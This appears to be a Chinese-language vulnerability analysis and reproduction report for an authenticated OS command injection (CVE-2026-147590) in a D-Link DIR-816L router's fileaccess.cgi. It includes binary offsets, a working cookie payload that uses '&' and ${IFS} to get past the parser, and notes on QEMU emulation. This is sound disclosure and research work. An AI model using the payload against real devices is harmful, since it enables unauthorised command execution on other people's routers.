# CVE-2026-147590 — D-Link DIR-816L SharePort `GetDirectServer` 命令注入

| | |
|---|---|
| CVE | CVE-2026-147590（2026-12-08 公开） |
| CWE | CWE-78 OS Command Injection |
| 固件 | DIR-816L rev.B **2.06b01**（`DIR816L_FW206b01.zip`，sha256 `29e2e873…`） |
| 组件 | `/htdocs/fileaccess.cgi`（MIPS-I BE, uClibc 0.9.30.3） |
| 入口 | `GET /dws/api/GetDirectServer`，cookie `uid=`（会话 id） |
| 前提 | 已认证的 WebAccess 用户 |
| 镜像 | `yixuan/dlink-dir816l:2.06b01` |

## 结论

`GetDirectServer` 把两个字符串拼进 shell 命令行再交给 `system()`，没有转义：

```c
sprintf(buf, "xmldbc -P /etc/scripts/wfa_igd_handle.php -V MODE=DS_IPT "
             "-V C_IP=%s -V E_PORT=%d -V SSL=%d -V IGD_PORT=%d -V S_ID=%s &",
        clientip, e_port, ssl, igd_port, s_id);
system(buf);
```

**公告说的是 `clientip`，但在这个版本里 `clientip` 注入不了。**
参数解析器在 `0x40b6c0` 调 `inet_pton(AF_INET, ...)`，非点分四段地址一律
`{"status":"fail","errno":5001}`，走不到 sink。实测 `clientip=203.0.113.9;id`
和 ``clientip=1.2.3.4`id` `` 都被挡下。

**可注入的是 `S_ID`** —— 也就是 `HTTP_COOKIE` 里 `uid=` 的值。会话校验只比对
记录内容与 uid 是否完全相等，不限制字符集，元字符可以一路到达 `system()`。

能用的最小 payload：

```
Cookie: uid=A1x&echo${IFS}[MARKSTART]CVE2026147590PWNED[MARKEND]
```

三个约束把它塑造成这个样子：

- 固件 `/bin/sh` 是 BusyBox v1.14.1，**不实现 `$()`**，原文直通；
- **反引号出现两次就过不了 cookie 解析**（一个可以，两个返回 5003），而命令替换
  至少需要两个——所以命令替换这条路在投递层就被掐断了；
- 字面空格会终止 cookie 值，`;` 会让整个 cookie 解析失败。

剩下的只有一条路：用 `&` 直接接一条新命令，用 `${IFS}` 提供空格。

代码位置（本版二进制 `29132dfe…`）：

| 地址 | 作用 |
|---|---|
| `0x43332c` | handler 表基址，第 30 项 `GetDirectServer` → `0x40f700` |
| `0x40f8bc` | 唯一调用点，GetDirectServer handler 内部 |
| `0x40c770` | 注入构造函数入口 |
| `0x40c7b0` | `sprintf`，格式串在 `0x420cfc` |
| `0x40c7c8` | `system` |
| `0x40b6c0` | `clientip` 的 `inet_pton` 校验（返回 1 才继续） |

`python3 analysis.py xrefs 0x40c770` → `['0x40f8bc']`，可自行复算。

## 证据

`system()` 起的是 CGI 的子进程，继承它的 stdout —— 也就是那条 HTTP 连接的
socket。所以注入命令自己的输出，直接出现在**同一次请求的响应体里**：

```
{"status":"ok", "errno":5002, "serverip":"10.0.2.15", "port":"1313162331"}
[MARKSTART]CVE2026147590PWNED[MARKEND]
```

归因由构造保证：良性请求的响应体里根本不出现这个标记。不用串口，是因为串口被
固件自己的守护进程共用（`wfa_igd_handle.php` 会打印 `upnpc` 的 usage 文本），
标记混在里面无法归因到某一次请求。

发 payload 时**不要经过宿主 shell**：`$`、`&`、反引号都会被 bash 先展开，
曾因此把一次成功的注入读成了失败。用 `tools/probe_sink.py` 或 `poc.py`。

## 1. 为什么不用 qemu-user

第一版镜像按常规做法搭：`qemu-mips-static` + 解包 rootfs + 直接跑 CGI。CGI 能跑，
会话、参数、派发全部打通，然后死在 handler 里：

```
clone(CLONE_VM|CLONE_FS|CLONE_FILES|CLONE_SIGHAND|CLONE_SYSVSEM,
      child_stack=0x0044c2f0, ...) = -1 errno=22 (Invalid argument)
```

这是 uClibc 0.9.30.3 的 linuxthreads `pthread_create`：不带 `CLONE_THREAD` 的裸
`CLONE_VM` clone。**qemu-user 拒绝这个组合**，而真实内核接受。

`docker/probe-user-clone.c` 把这条边界钉死，qemu 7.2 与 10.0 结果一致：

```
linuxthreads: VM|FS|FILES|SIGHAND|SYSVSEM    REJECTED errno=22
same + CLONE_THREAD (modern glibc)           accepted
```

线程起不来 → handler 提前返回 → `system()` 从未被调用。rootfs 怎么补都没用，
这是模拟器的限制。

所以镜像改成**真内核**：QEMU malta 板 + 主线 big-endian MIPS 内核（TCG，不需要 KVM），
固件 SquashFS 树作 initrd，跑固件自带的 `/sbin/httpd`。

**内核必须大端。** `malta_defconfig` 默认小端，小端内核会让每个固件二进制
`exec` 失败（ENOEXEC）。构建脚本里显式 `CONFIG_CPU_BIG_ENDIAN=y`。

## 2. 环境

```sh
./docker/build-malta-kernel.sh   # 编译 malta 内核（Debian 无 mips 内核包）
./docker/build-image.sh          # 构建镜像 + 导出 tar/sha256
./run.sh                         # 起容器 + 跑 PoC + 抓包
```

httpd 配置不是编的，是照固件自己的 `/etc/services/HTTP/httpcfg.php` 抄的：
`Alias /dws` → `Location /htdocs/fileaccess.cgi`、`PathInfo On`、
`External { /htdocs/fileaccess.cgi { * } }`。只有 `Family/Address/Port` 三行不是。

## 3. 不声称

见 `REPORT.md` 第 6 节。要点：不是认证绕过；会话记录是构造的，没跑真实登录；
`xmldb` 是桩；`iptables` 在镜像里不存在；没跑真机；没有修复版本可对照。
